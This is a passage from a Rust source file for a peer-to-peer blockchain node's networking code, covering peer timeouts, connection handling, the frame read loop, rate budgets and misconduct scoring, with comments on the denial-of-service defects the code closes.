                // reading — waiting for the lock, a budget, or room in this
                // peer's queue, which its writer's timeout bounds. Neither
                // silent nor late for its handshake in this round.
                if p.rx.is_busy(now) {
                    continue;
                }
                // Silence is counted from the last bytes, not from the last
                // whole frame: a block arriving slowly is no silence (see
                // `Rx`). A frame that drips is bounded by MIN_FRAME_RATE in
                // the read loop.
                let partial = p.rx.partial_at();
                let heard = partial.map_or(p.last_received, |t| t.max(p.last_received));
                let silence = now.saturating_duration_since(heard);
                let since_frame = now.saturating_duration_since(p.last_received);
                if silence >= max_silence() {
                    let ping = match p.pending_ping {
                        Some(at) => format!(
                            "ping unanswered for {} s",
                            now.saturating_duration_since(at).as_secs()
                        ),
                        None => "no ping pending".to_string(),
                    };
                    report_peer_drop(
                        &self.stats,
                        p,
                        DropReason::Silent,
                        &format!(
                            "for {} s (last frame {} s ago, {ping}, {} MiB queued)",
                            silence.as_secs(),
                            since_frame.as_secs(),
                            mib(p.writer.queued_bytes())
                        ),
                    );
                    dead.push(*id);
                } else if !p.handshaked
                    && now.saturating_duration_since(p.connected_at)
                        >= if p.outbound && self.is_entry_point(p.addr) {
                            HANDSHAKE_TIMEOUT_ENTRY
                        } else {
                            HANDSHAKE_TIMEOUT
                        }
                {
                    // Handshake never completed within the time limit: the
                    // inbound slot must not stay squatted by a connection that
                    // only fidgets. See HANDSHAKE_TIMEOUT, and
                    // HANDSHAKE_TIMEOUT_ENTRY for the entry points we dial.
                    let missing = if p.version_received {
                        "its verack"
                    } else {
                        "its version"
                    };
                    report_peer_drop(
                        &self.stats,
                        p,
                        DropReason::Handshake,
                        &format!(
                            "after {} s ({missing} was not received)",
                            now.saturating_duration_since(p.connected_at).as_secs()
                        ),
                    );
                    dead.push(*id);
                } else if since_frame >= ping_after()
                    && p.pending_ping.map_or(true, |at| {
                        // Asked again while a long frame keeps arriving: the
                        // peer then hears from us at least every PING_AFTER,
                        // and a sender that judges silence on whole frames,
                        // as 0.6.4 does, does not drop us in the middle of
                        // the block it is sending.
                        partial.is_some() && now.saturating_duration_since(at) >= ping_after()
                    })
                {
                    p.pending_ping = Some(now);
                    to_ping.push(p.writer.clone());
                }
            }
            g.nonce
        };
        for e in to_rerequest {
            self.send_to(e.peer, &e.message);
        }
        // Announced transactions that waited for a peer's budget: asked for
        // now if it has refilled, even if that peer has gone quiet since.
        let waiting: Vec<(u64, Message)> = {
            let mut g = self.shared.lock().unwrap();
            let ids: Vec<u64> = g.peers.keys().copied().collect();
            ids.into_iter()
                .filter_map(|id| Self::request_waiting_txs(&mut g, id, now).map(|m| (id, m)))
                .collect()
        };
        for (id, m) in waiting {
            self.send_to(id, &m);
        }
        // Queued outside the lock, and never waited for: a clogged peer only
        // misses its ping, and its own silence timeout drops it.
        if !to_ping.is_empty() {
            let frame = frame_of(&Message::Ping(nonce), magic);
            for writer in to_ping {
                // Forced: its answer is awaited — `pending_ping` is set.
                let _ = writer.push_force(frame.clone());
            }
        }
        let dropped = dead.len();
        for id in dead {
            // `disconnect` closes the socket in both directions: the read
            // loop, which was waiting, exits with an error and its thread dies.
            self.disconnect(id);
        }
        self.warn_peers_predating_activation();
        self.warn_peers_predating_forfeit();
        // The channel component's timed work: a handshake to retry, one that
        // waited too long to forget.
        if let Some(sink) = self.channel_sink() {
            sink.tick();
        }
        dropped
    }

    /// The established peers that do not follow the policy activation of
    /// this network ([`follows_activation`]): zero where it has no
    /// transition.
    pub fn peers_predating_activation(&self) -> usize {
        let g = self.shared.lock().unwrap();
        g.peers
            .values()
            .filter(|p| p.handshaked && !follows_activation(g.network, p.version))
            .count()
    }

    /// The established peers that do not follow the height of `Forfeit` on
    /// this network ([`reads_forfeits`]): zero where it has no transition.
    pub fn peers_predating_forfeit(&self) -> usize {
        let g = self.shared.lock().unwrap();
        g.peers
            .values()
            .filter(|p| p.handshaked && !reads_forfeits(g.network, p.version))
            .count()
    }

    /// Logs a warning, once per link, for each established peer that predates
    /// the policy activation, from [`crate::consensus::POLICY_ACTIVATION_NOTICE`]
    /// blocks before the activation height on: one line for all the peers
    /// not yet named, at most every [`ACTIVATION_WARNING_INTERVAL`], their
    /// user agents escaped ([`activation_warning`]). Such a node stops at the first
    /// block carrying a policy: its operator must upgrade it before then, and
    /// ours should know that this link will not last. Called at every
    /// maintenance round; returns how many peers were warned about now.
    pub fn warn_peers_predating_activation(&self) -> usize {
        let count = self.warn_older_peers(
            &self.activation_warned,
            follows_activation,
            crate::policy::activation_height,
            activation_warning,
        );
        self.stats
            .peers_predating_activation_warned
            .fetch_add(count as u64, Ordering::Relaxed);
        count
    }

    /// The same for the peers that predate the height of `Forfeit`
    /// ([`forfeit_warning`]): such a node leaves the chain at the first block
    /// that spends an output under the rule.
    pub fn warn_peers_predating_forfeit(&self) -> usize {
        self.warn_older_peers(
            &self.forfeit_warned,
            reads_forfeits,
            crate::forfeit::activation_height,
            forfeit_warning,
        )
    }

    /// One line about the peers that do not follow a rule, by their protocol
    /// version, from the notice before its height on.
    fn warn_older_peers(
        &self,
        warned: &Mutex<Warned>,
        follows: fn(Network, u32) -> bool,
        activation_height: fn(Network) -> u64,
        line: fn(u64, u64, &[OlderPeer]) -> String,
    ) -> usize {
        let (network, tip, peers, older) = {
            let g = self.shared.lock().unwrap();
            let older: Vec<(u64, SocketAddr, u32, String)> = g
                .peers
                .iter()
                .filter(|(_, p)| p.handshaked && !follows(g.network, p.version))
                .map(|(id, p)| (*id, p.addr, p.version, p.user_agent.clone()))
                .collect();
            let peers: HashSet<u64> = g.peers.keys().copied().collect();
            (g.network, g.chain.height(), peers, older)
        };
        let mut warned = warned.lock().unwrap();
        warned.links.retain(|id| peers.contains(id));
        // Where the rule has no height, or none before which it is closed,
        // every peer follows it: nobody is left to name.
        let h = activation_height(network);
        if tip.saturating_add(crate::consensus::POLICY_ACTIVATION_NOTICE) < h {
            return 0;
        }
        let fresh: Vec<(u64, SocketAddr, u32, String)> = older
            .into_iter()
            .filter(|(id, ..)| !warned.links.contains(id))
            .collect();
        if fresh.is_empty() {
            return 0;
        }
        // One line for all of them, at most every interval: a peer that
        // reconnects over and over, under a new link each time, must not
        // flood the log. The peers of a round held back stay unmarked, and
        // come in the next line.
        if warned
            .at
            .is_some_and(|t| t.elapsed() < ACTIVATION_WARNING_INTERVAL)
        {
            return 0;
        }
        warned.at = Some(Instant::now());
        let named: Vec<OlderPeer> = fresh
            .into_iter()
            .map(|(id, addr, version, agent)| {
                warned.links.insert(id);
                (addr, version, agent)
            })
            .collect();
        eprintln!("{}", line(h, tip, &named));
        named.len()
    }

    pub fn mempool_len(&self) -> usize {
        self.shared.lock().unwrap().mempool.len()
    }

    /// What tells whether the lock of this node comes free: see
    /// [`crate::shutdown::not_left_half_changed`].
    pub fn lock_probe(&self) -> crate::shutdown::Probe {
        crate::shutdown::probe(&self.shared)
    }

    /// Runs `f` with exclusive access to the chain.
    pub fn with_chain<R>(&self, f: impl FnOnce(&mut Chain) -> R) -> R {
        let mut g = self.shared.lock().unwrap();
        f(&mut g.chain)
    }

    /// Runs `f` with exclusive access to the mempool. What it hands to the
    /// wallet's file of pending payments is written once the lock is let
    /// go, before this returns: see [`crate::mempool::writing_after_unlock`].
    pub fn with_mempool<R>(&self, f: impl FnOnce(&mut Mempool) -> R) -> R {
        crate::mempool::writing_after_unlock(|| {
            let mut g = self.shared.lock().unwrap();
            f(&mut g.mempool)
        })
    }

    /// Runs `f` with exclusive access to the chain **and** the mempool.
    ///
    /// Both live under the same lock. Calling `with_chain` inside
    /// `with_mempool` — or the reverse — would take it twice and freeze the
    /// node on the spot. Any operation that needs both goes through here.
    ///
    /// As [`Self::with_mempool`], the wallet's file of pending payments is
    /// written once the lock is let go.
    pub fn with_chain_and_mempool<R>(&self, f: impl FnOnce(&mut Chain, &mut Mempool) -> R) -> R {
        crate::mempool::writing_after_unlock(|| {
            let mut g = self.shared.lock().unwrap();
            let Shared {
                ref mut chain,
                ref mut mempool,
                ..
            } = *g;
            f(chain, mempool)
        })
    }

    pub fn shutdown(&self) {
        self.stop.store(true, Ordering::Relaxed);
    }

    fn is_stopped(&self) -> bool {
        self.stop.load(Ordering::Relaxed)
    }

    /// Opens a listening port and accepts connections in the background.
    pub fn listen(&self, addr: &str) -> std::io::Result<SocketAddr> {
        let listener = TcpListener::bind(addr)?;
        let local = listener.local_addr()?;
        let node = self.clone();
        std::thread::spawn(move || {
            for stream in listener.incoming() {
                if node.is_stopped() {
                    break;
                }
                match stream {
                    Ok(s) => {
                        let address = s.peer_addr().ok();
                        node.accept_inbound(s, address);
                    }
                    // Out of file descriptors, a connection reset before it
                    // was taken: not a reason to stop listening for good, as
                    // up to 0.6.4, until the node was restarted.
                    Err(_) => std::thread::sleep(Duration::from_millis(100)),
                }
            }
        });
        Ok(local)
    }

    /// Admits an inbound connection from `address`, or refuses it, saying
    /// why to the log and to the caller ([`REFUSED_GROUP_FULL`]).
    fn accept_inbound(&self, s: TcpStream, address: Option<SocketAddr>) {
        if !self.note_arrival(address) {
            report_rejection(address, "its address group arrived too often");
            send_refusal(s, self.magic, REFUSED_GROUP_ARRIVALS);
            return;
        }
        match self.inbound_decision(address) {
            InboundDecision::Refuse(reason) => {
                report_rejection(address, reason);
                let code = if reason == GROUP_SLOTS_TAKEN {
                    REFUSED_GROUP_FULL
                } else {
                    REFUSED_FULL
                };
                send_refusal(s, self.magic, code);
                return;
            }
            InboundDecision::Evict(id) => {
                self.stats.inbound_evicted.fetch_add(1, Ordering::Relaxed);
                self.disconnect(id);
            }
            InboundDecision::Admit => {}
        }
        self.start_peer(s, false);
    }

    /// The entry point that last explained, within [`REFUSAL_MEMORY`], that
    /// it refused our connection for `code` ([`REFUSED_GROUP_FULL`] and the
    /// others).
    pub fn entry_refusal(&self, code: &str) -> Option<SocketAddr> {
        let g = self.shared.lock().unwrap();
        g.entry_refusals
            .get(code)
            .filter(|(_, at)| at.elapsed() < REFUSAL_MEMORY)
            .map(|(a, _)| *a)
    }

    /// Why `addr` last refused our connection, within [`REFUSAL_MEMORY`], if
    /// it said so.
    pub fn refusal_from(&self, addr: SocketAddr) -> Option<&'static str> {
        let g = self.shared.lock().unwrap();
        g.entry_refusals
            .iter()
            .filter(|(_, (a, at))| *a == addr && at.elapsed() < REFUSAL_MEMORY)
            .max_by_key(|(_, (_, at))| *at)
            .map(|(code, _)| *code)
    }

    /// Connects to a peer and starts the handshake.
    pub fn connect(&self, addr: SocketAddr) -> std::io::Result<u64> {
        // Through the proxy when there is one: never in the clear.
        if let Some(proxy) = self.proxy() {
            let target = match addr {
                SocketAddr::V4(a) => crate::socks::Target::V4(a.ip().octets(), a.port()),
                SocketAddr::V6(_) => {
                    return Err(std::io::Error::other(
                        "IPv6 is not supported through a proxy",
                    ))
                }
            };
            if self.dial_postponed(addr, Instant::now()) {
                return Err(std::io::Error::other(DIAL_POSTPONED));
            }
            let stream = crate::socks::connect(proxy, &target, crate::socks::TOR_CONNECT_TIMEOUT)
                .map_err(|e| {
                self.note_link_failed(addr, Instant::now());
                e
            })?;
            return Ok(self.start_peer_as(stream, true, Some(addr)));
        }
        if self.dial_postponed(addr, Instant::now()) {
            return Err(std::io::Error::other(DIAL_POSTPONED));
        }
        // Four seconds: enough for a slow link, not enough for a batch of
        // silent addresses to hold the maintenance loop for a minute.
        let stream = TcpStream::connect_timeout(&addr, Duration::from_secs(4)).map_err(|e| {
            self.note_link_failed(addr, Instant::now());
            e
        })?;
        Ok(self.start_peer(stream, true))
    }

    fn start_peer(&self, stream: TcpStream, outbound: bool) -> u64 {
        self.start_peer_as(stream, outbound, None)
    }

    /// Like `start_peer`, filing the peer under `label` instead of the
    /// socket's remote end: behind a proxy, that end is the proxy itself.
    fn start_peer_as(&self, stream: TcpStream, outbound: bool, label: Option<SocketAddr>) -> u64 {
        let _ = stream.set_read_timeout(Some(READ_TIMEOUT));
        // Without a write timeout, a peer that never takes in its bytes blocks
        // the thread writing to it indefinitely — while holding the mutex of
        // its stream. Since broadcasts write to every peer, a single silent
        // peer ended up blocking the entire propagation.
        let _ = stream.set_write_timeout(Some(WRITE_TIMEOUT));
        let _ = stream.set_nodelay(true);
        let addr = label.unwrap_or_else(|| {
            stream
                .peer_addr()
                .unwrap_or_else(|_| "0.0.0.0:0".parse().unwrap())
        });
        let reader = match stream.try_clone() {
            Ok(f) => f,
            Err(_) => return 0,
        };

        let writer = match Outbox::start(stream) {
            Ok(w) => w,
            Err(_) => return 0,
        };
        let id = self.next_id.fetch_add(1, Ordering::Relaxed);
        let rx: Arc<Rx> = Arc::default();

        {
            let mut g = self.shared.lock().unwrap();
            g.peers.insert(
                id,
                Peer {
                    addr,
                    writer: writer.clone(),
                    rx: rx.clone(),
                    outbound,
                    snapshot_bucket: TokenBucket::new(Instant::now()),
                    tx_bucket: TokenBucket::for_transactions(Instant::now()),
                    cmpct_bucket: TokenBucket::for_compact_announcements(Instant::now()),
                    headers_bucket: TokenBucket::for_header_requests(Instant::now()),
                    addr_bucket: TokenBucket::for_addresses(Instant::now()),
                    addr_added: 0,
                    onion_added: 0,
                    expected_headers: 0,
                    headers_asked: None,
                    headers_renewed: None,
                    requested_bodies: HashMap::new(),
                    bodies_to_request: VecDeque::new(),
                    more_expected: false,
                    headers_owed: false,
                    version_received: false,
                    version_sent: outbound,
                    handshaked: false,
                    ban_score: 0,
                    user_agent: String::new(),
                    channels: false,
                    chan_bucket: TokenBucket::for_channel_messages(Instant::now()),
                    reach_bucket: TokenBucket::for_reach_messages(Instant::now()),
                    ping_bucket: TokenBucket::for_pings(Instant::now()),
                    getdata_bucket: TokenBucket::for_getdata(Instant::now()),
                    last_useful: None,
                    last_block: None,
                    deep_forks: 0,
                    start_height: 0,
                    pending: HashMap::new(),
                    consecutive_orphans: 0,
                    mempool_offered: false,
                    version: 0,
                    remote_nonce: None,
                    last_received: Instant::now(),
                    last_delivered: Instant::now(),
                    body_overdue_rounds: 0,
                    last_body_delivered: Instant::now(),
                    late_bodies: VecDeque::new(),
                    pending_ping: None,
                    requested_txs: HashMap::new(),
                    announced_waiting: VecDeque::new(),
                    connected_at: Instant::now(),
                },
            );
        }

        // The connecting side speaks first.
        if outbound {
            let open = self.channels_enabled();
            let (nonce, height, user_agent) = {
                let g = self.shared.lock().unwrap();
                let open = open && crate::policy::reached(g.network, g.chain.height());
                (g.nonce, g.chain.height(), self.user_agent(g.network, open))
            };
            let v = Message::Version {
                version: PROTOCOL_VERSION,
                timestamp: unix_now(),
                nonce,
                user_agent,
                start_height: height,
            };
            let _ = writer.push_force(frame_of(&v, self.magic));
        }

        let node = self.clone();
        std::thread::spawn(move || {
            let hung_up = node.read_loop(id, reader, &rx);
            if hung_up {
                node.note_young_hangup(id);
            }
            node.disconnect(id);
        });
        id
    }

    fn disconnect(&self, id: u64) {
        // The peer leaves the table under the lock; its socket is closed after.
        // Closing never waits — up to v0.4.8 it took the socket's mutex, held
        // by any write in progress, for up to WRITE_TIMEOUT, **while holding
        // the node's lock**: one stalled peer then froze the whole node.
        let removed = {
            let mut g = self.shared.lock().unwrap();
            let network = g.network;
            let removed = g.peers.remove(&id).map(|p| {
                let channel = channel_link(network, &p);
                (p, channel)
            });
            // A link to an entry point that ended before its handshake, or
            // early, failed: the next dial waits (DIAL_BACKOFF_BASE). One
            // that lasted is a success and clears the wait.
            if let Some((p, _)) = &removed {
                if p.outbound && self.is_entry_point(p.addr) {
                    let now = Instant::now();
                    let lasted = now.saturating_duration_since(p.connected_at) >= ENTRY_LINK_STABLE;
                    if p.handshaked && lasted {
                        g.entry_backoff.remove(&p.addr);
                    } else {
                        self.delay_dial(&mut g, p.addr, now, true, Duration::ZERO);
                    }
                }
            }
            removed
        };
        // Its report, written now that the lock is let go.
        write_drop_reports(&self.stats);
        self.seal_peer_left(id);
        if let Some((p, channel)) = removed {
            p.writer.close();
            if channel {
                if let Some(sink) = self.channel_sink() {
                    sink.on_peer_disconnected(id);
                }
            }
        }
    }

    /// Reads the message at the start of `buffer`.
    ///
    /// The bytes are a stranger's, and nothing is held or changed while they
    /// are read: a failure of this program there loses that peer, as an
    /// unreadable frame does, and not the node. Past this point a message
    /// changes what several locks hold in turn, and a thread that dies stops
    /// the node: see [`crate::shutdown::stop_when_a_thread_dies`].
    fn read_frame(&self, buffer: &[u8]) -> Result<(Message, usize), WireError> {
        crate::shutdown::serving_a_request(|| {
            #[cfg(feature = "audit")]
            if READING_FAILS.load(Ordering::SeqCst) {
                panic!("injected");
            }
            Message::parse(buffer, self.magic)
        })
        .unwrap_or(Err(WireError::InvalidContent("this node failed on it")))
    }

    /// A peer's read loop.
    ///
    /// The buffer never grows beyond the maximum size of a frame: this is what
    /// prevents a peer from exhausting memory by announcing a gigantic payload
    /// and then sending nothing. Returns whether the peer hung up (its end
    /// closed or reset), rather than this node letting it go.
    ///
    /// What it shows of a frame still arriving goes to `rx`: see [`Rx`].
    fn read_loop(&self, id: u64, mut stream: TcpStream, rx: &Rx) -> bool {
        let mut buffer: Vec<u8> = Vec::with_capacity(64 * 1024);
        let mut chunk = [0u8; 32 * 1024];
        // Every frame takes the node's lock; a peer sending a million empty
        // pongs a second kept two cores busy (red-team campaign 7, P4). Far
        // above any honest pace, a peer beyond the budget is let go.
        let mut frames = FrameBudget::new(Instant::now());
        // When the frame in the buffer started to arrive, counted from the
        // moment this loop was ready to read it: the time it spent handling
        // the previous frame is ours, not the peer's.
        let mut frame_started: Option<Instant> = None;

        loop {
            if self.is_stopped() {
                return false;
            }
            let n = match stream.read(&mut chunk) {
                Ok(0) => return true,
                Ok(n) => n,
                Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                    if let Some(t) = frame_started {
                        let age = rx.now().saturating_duration_since(t);
                        if frame_too_slow(age, buffer.len()) {
                            self.report_slow_frame(id, &buffer, age);
                            return false;
                        }
                    }
                    continue;
                }
                // A read cut short by a signal, not by the peer. On Linux a
                // socket with a receive timeout fails every blocked read with
                // EINTR once the process resumes from a stop (SIGSTOP or
                // Ctrl-Z, then SIGCONT), handler or not: treated as fatal, a
                // pause of a few seconds dropped every live link at once.
                Err(e) if e.kind() == std::io::ErrorKind::Interrupted => continue,
                Err(_) => return true,
            };
            buffer.extend_from_slice(&chunk[..n]);

            if buffer.len() > MAX_PAYLOAD + HEADER_LEN {
                self.drop_for_frame(id, MISCONDUCT_MALFORMED * 10, "frame beyond the largest");
                return false;
            }

            loop {
                match self.read_frame(&buffer) {
                    Ok((msg, consumed)) => {
                        buffer.drain(..consumed);
                        frame_started = None;
                        rx.set_body(None);
                        // Cleared when the handler returns, and when this
                        // loop ends the peer is gone.
                        rx.set_busy(true);
                        let handshaked = || {
                            self.shared
                                .lock()
                                .unwrap()
                                .peers
                                .get(&id)
                                .is_some_and(|p| p.handshaked)
                        };
                        if !frames.take(Instant::now(), handshaked) {
                            self.drop_for_frame(
                                id,
                                MISCONDUCT_MALFORMED,
                                "frames beyond its budget",
                            );
                            return false;
                        }
                        if msg.carries_policy_output() && self.policy_is_malformed_from(id, &msg) {
                            self.drop_for_frame(
                                id,
                                MISCONDUCT_MALFORMED,
                                "malformed policy output",
                            );
                            return false;
                        }
                        if matches!(msg, Message::Channel(_)) {
                            self.wait_channel_budget(id);
                        }
                        if !self.handle(id, msg) {
                            return false;
                        }
                        rx.set_busy(false);
                    }
                    Err(WireError::Incomplete) => break,
                    Err(e) => {
                        let last = format!("unreadable frame ({e:?})");
                        self.drop_for_frame(id, MISCONDUCT_MALFORMED, &last);
                        // Lost framing cannot be recovered: we disconnect.
                        return false;
                    }
                }
            }

            // What is left is one frame still arriving, or nothing.
            if buffer.is_empty() {
                rx.partial_at.store(0, Ordering::Relaxed);
                continue;
            }
            let now = rx.now();
            rx.partial_at.store(stamp(now), Ordering::Relaxed);
            match frame_started {
                None => {
                    frame_started = Some(now);
                    rx.set_body(body_in_frame(&buffer).map(|b| (b, now)));
                }
                Some(t) => {
                    if rx.body().is_none() {
                        rx.set_body(body_in_frame(&buffer).map(|b| (b, t)));
                    }
                    // A frame that has been arriving for longer than the
                    // silence limit must keep a sane pace: see
                    // MIN_FRAME_RATE.
                    let age = now.saturating_duration_since(t);
                    if frame_too_slow(age, buffer.len()) {
                        self.report_slow_frame(id, &buffer, age);
                        return false;
                    }
                }
            }
        }
    }

    /// Says that peer `id` is let go for a frame below [`MIN_FRAME_RATE`]:
    /// what came of it, out of how much, in how long.
    fn report_slow_frame(&self, id: u64, buffer: &[u8], age: Duration) {
        let whole = buffer
            .get(16..20)
            .map(|l| HEADER_LEN + u32::from_le_bytes([l[0], l[1], l[2], l[3]]) as usize);
        let detail = match whole {
            Some(whole) => format!(
                "({} of {} MiB in {} s)",
                mib(buffer.len()),
                mib(whole),
                age.as_secs()
            ),
            None => format!(
                "({} bytes of a frame header in {} s)",
                buffer.len(),
                age.as_secs()
            ),
        };
        let g = self.shared.lock().unwrap();
        if let Some(p) = g.peers.get(&id) {
            report_peer_drop(&self.stats, p, DropReason::SlowFrame, &detail);
        }
    }

    /// Waits, reading nothing more from peer `id`, until its budget for
    /// channel messages has room for one (see [`CHAN_BUCKET_MAX`]). A peer
    /// sending faster than the budget is slowed down, as TCP slows a sender
    /// whose reader does not keep up, and its messages are taken in order: a
    /// flood is still served at [`CHAN_RATE_PER_SEC`] at most, but an honest
    /// burst loses nothing. Called by the peer's own read loop, outside every
    /// lock; returns at once for a peer gone or a node stopping.
    fn wait_channel_budget(&self, id: u64) {
        let step = Duration::from_millis(1000 / CHAN_RATE_PER_SEC);
        loop {
            if self.is_stopped() {
                return;
            }
            let room = {
                let mut g = self.shared.lock().unwrap();
                match g.peers.get_mut(&id) {
                    Some(p) => p.chan_bucket.has_with(
                        1,
                        Instant::now(),
                        CHAN_BUCKET_MAX,
                        CHAN_RATE_PER_SEC,
                    ),
                    None => true,
                }
            };
            if room {
                return;
            }
            std::thread::sleep(step);
        }
    }

    /// [`policy_output_is_malformed`] for a message of peer `id`, against
    /// our tip and what we asked that peer for.
    fn policy_is_malformed_from(&self, id: u64, msg: &Message) -> bool {
        // The identifier is hashed outside the lock, and only for a
        // transaction that carries a policy output.
        let txid = match msg {
            Message::Tx(t) => Some(t.txid()),
            _ => None,
        };
        let (network, tip, version, asked) = {
            let g = self.shared.lock().unwrap();
            let (version, asked) = g
                .peers
                .get(&id)
                .map(|p| {
                    let asked = match msg {
                        Message::Tx(_)
                            if txid.is_some_and(|t| p.requested_txs.contains_key(&t)) =>
                        {
                            Asked::Tx
                        }
                        Message::BlockTxn { block, .. } => p
                            .pending
                            .get(block)
                            .map_or(Asked::No, |(c, _)| Asked::BlockAt(c.header.height)),
                        _ => Asked::No,
                    };
                    (p.version, asked)
                })
                .unwrap_or((0, Asked::No));
            (g.network, g.chain.height(), version, asked)
        };
        policy_output_is_malformed(network, tip, version, asked, msg)
    }

    /// A transaction that only its author could have made invalid.
    fn tx_invalid_in_itself(e: &crate::mempool::MempoolError) -> bool {
        use crate::mempool::MempoolError as M;
        use crate::validate::ValidationError as V;
        match e {
            // "I cannot verify" is not "you are lying": see
            // `locally_unverifiable_scheme`.
            M::Validation(v) if locally_unverifiable_scheme(v).is_some() => false,
            // A policy output our next block cannot carry yet, from a peer
            // ahead of us: the height, not its author, makes it invalid. Where
            // the peer could not honestly be ahead, the message never got
            // this far (`policy_output_is_malformed`).
            M::Validation(V::SchemeForbiddenOnNetwork(crate::sig::SchemeId::Policy)) => false,
            // The same for a name, which opens at a height of its own: a peer
            // a block ahead of us relays registrations our next block cannot
            // carry yet.
            M::Validation(V::SchemeForbiddenOnNetwork(
                crate::sig::SchemeId::NameTag | crate::sig::SchemeId::NameKey,
            )) => false,
            // A name taken, or an owner full, may be a race between two
            // honest registrations: the other one reached us first. Every
            // other broken name rule is its author's.
            M::Validation(V::Name(n)) => !matches!(
                n,
                crate::names::NameError::Taken | crate::names::NameError::OwnerFull
            ),
            M::Validation(
                V::Signature(_)
                | V::KeyDoesNotMatchLock
                | V::Transaction(_)
                | V::ValueNotConserved { .. }
                | V::SchemeForbiddenOnNetwork(_)
                | V::DustOutput { .. },
            ) => true,
            // A policy spend that does not satisfy its policy is made so by
            // its author — wrong preimage, branch, lock, extra bytes — except
            // a time lock not yet expired, which an honest relay can send a
            // block early.
            M::Validation(V::Policy(p)) => {
                !matches!(p, crate::policy::PolicyError::TooEarly { .. })
            }
            _ => false,
        }
    }

    /// Adds `points` to the peer's score, for `last`. Returns whether the
    /// peer may stay: `false` once its score reaches [`BAN_THRESHOLD`], said
    /// in the log ([`report_drop`]).
    fn penalize(&self, id: u64, points: u32, last: &str) -> bool {
        let mut g = self.shared.lock().unwrap();
        if let Some(p) = g.peers.get_mut(&id) {
            p.ban_score = p.ban_score.saturating_add(points);
            if p.ban_score >= BAN_THRESHOLD {
                report_banned(&self.stats, p, last);
                return false;
            }
        }
        true
    }

    /// The read loop lets peer `id` go for a frame it cannot take: `points`
    /// added for `last`, and the disconnect said whatever the score.
    fn drop_for_frame(&self, id: u64, points: u32, last: &str) {
        if self.penalize(id, points, last) {
            let g = self.shared.lock().unwrap();
            if let Some(p) = g.peers.get(&id) {
                report_peer_drop(
                    &self.stats,
                    p,
                    DropReason::Misconduct,
                    &format!("(score {}; last: {last})", p.ban_score),
                );
            }
        }
    }

    /// Verifies the proof of work of a received header **without** holding the
    /// global lock, and keeps the verdict for the chain.
    ///
    /// # The defect this closes
    ///
    /// A received block or compact announcement made us compute its
    /// memory-hard hash under the global lock — and, at the first block of an
    /// epoch, build that epoch's entire cache, several seconds on mainnet.
    /// During that time, no other peer was served and the wallet no longer
    /// responded. A peer only had to send headers with the correct context and
    /// wrong work to occupy the lock at will, within the limit of its score.
    ///
    /// The lock is now only taken for the cheap checks — handshake,
    /// announcement budget, connection to the chain, difficulty, timestamp:
    /// see [`Chain::header_to_prove`]. The hash is computed afterwards, with
    /// the lock released, and its verdict recorded in the chain's registry.
    /// The handler then takes its usual path, where the chain reads the
    /// verdict back instead of recomputing it. No rule changes: the checks are
    /// all redone under the lock, in the same order.
    ///
    /// A compact announcement that the peer's budget would reject is not
    /// computed: the budget comes before the work, here as under the lock.
    fn check_work_outside_lock(
        &self,
        id: u64,
        header: &crate::block::BlockHeader,
        announcement: bool,
    ) {
        let to_prove = {
            let g = self.shared.lock().unwrap();
            let Some(p) = g.peers.get(&id) else {
                return;
            };
            if !p.handshaked {
                return;
            }
            // A deep fork that would be left aside: no work to check.
            if deep_fork_refused(&g, header, id) {
                return;
            }
            if announcement
                && !p.requested_bodies.contains_key(&header.block_id())
                && !p.cmpct_bucket.available(
                    1,
                    Instant::now(),
                    CMPCT_BUCKET_MAX,
                    CMPCT_RATE_PER_SEC,
                )
            {
                return;
            }
            g.chain.header_to_prove(header, unix_now())
        }; // --- lock released: the computation that follows blocks nobody ---
        if let Some((engine, memo)) = to_prove {
            use crate::pow::PowEngine;
            memo.record(header.block_id(), engine.check(header));
            self.stats.work_outside_lock.fetch_add(1, Ordering::Relaxed);
        }
    }

    /// Waits until peer `id` may be served blocks again: see
    /// [`GETDATA_BUCKET_MAX`]. Only that peer's read loop waits — what it sends
    /// meanwhile stays in its socket — and the wait ends with the node or the
    /// connection.
    ///
    /// `need`: what the request will likely cost, so that a batch is served
    /// whole rather than cut short by an empty budget halfway.
    ///
    /// `bulk`: whether the node-wide budget is waited for too (whole blocks),
    /// see [`GETDATA_GLOBAL_MAX`].
    fn wait_for_serving_budget(&self, id: u64, need: u64, bulk: bool) {
        loop {
            let wait = {
                let g = self.shared.lock().unwrap();
                let now = Instant::now();
                // Its own budget, and all peers' together (campaign 10).
                let global = if bulk {
                    g.getdata_global.ready_in(
                        now,
                        GETDATA_GLOBAL_MAX,
                        GETDATA_GLOBAL_RATE_PER_SEC,
                        need,
                    )
                } else {
                    Duration::ZERO
                };
                match g.peers.get(&id) {
                    Some(p) => p
                        .getdata_bucket
                        .ready_in(now, GETDATA_BUCKET_MAX, GETDATA_RATE_PER_SEC, need)
                        .max(global),
                    None => return,
                }
            };
            if wait.is_zero() || self.is_stopped() {
                return;
            }
            std::thread::sleep(wait.min(Duration::from_millis(500)));
        }
    }

    /// Handles a message. Returns `false` if the connection must be dropped.
    ///
    /// What the message makes the pool hand to the wallet's file of pending
    /// payments (a stranger raised the fee of a penalty of this node's) is
    /// written once the node's lock is let go, before this returns: see
    /// [`crate::mempool::writing_after_unlock`].
    fn handle(&self, id: u64, msg: Message) -> bool {
        crate::mempool::writing_after_unlock(|| self.handle_message(id, msg))
    }

    fn handle_message(&self, id: u64, msg: Message) -> bool {
        // Read before the lock: whether our `Version` may advertise channels.
        let channels_enabled = self.channels_enabled();
        let mut outgoing: Vec<Outgoing> = Vec::new();
        let mut drop_peer = false;
        // Set under the lock, acted on after it is released: a channel message
        // to hand to the channel component (off the chain lock, so it may do
        // cryptography), and a misconduct score for an unsolicited one.
        let mut channel_in: Option<(Vec<u8>, ChannelLink)> = None;
        let mut channel_penalty: u32 = 0;
        // Set when this message completes the handshake with a channel-capable
        // peer: once the lock is released, the channel component is told, so
        // it can start its session with that peer.
        let mut channel_peer_ready: Option<ChannelLink> = None;
        // A reach announcement to check off the lock.
        let mut reach_in: Option<Box<crate::wire::Reach>> = None;
        // A message about seals, and a new peer that reads them: both for
        // once the lock is released.
        let mut seals_in: Option<Message> = None;
        let mut seal_peer = false;
        // An older link to the same node that a configured onion link
        // replaces: closed once the lock is released.
        let mut replaced_peer: Option<u64> = None;

        // A request to serve blocks waits, here in the peer's own read loop
        // and off the lock, until its budget allows it.
        // A batch of several blocks waits for half the burst, so that it is
        // served whole; anything else, for the budget to be above zero.
        let need = match &msg {
            Message::GetData(v)
                if v.iter().filter(|i| !matches!(i.kind, InvKind::Tx)).count() > 1 =>
            {
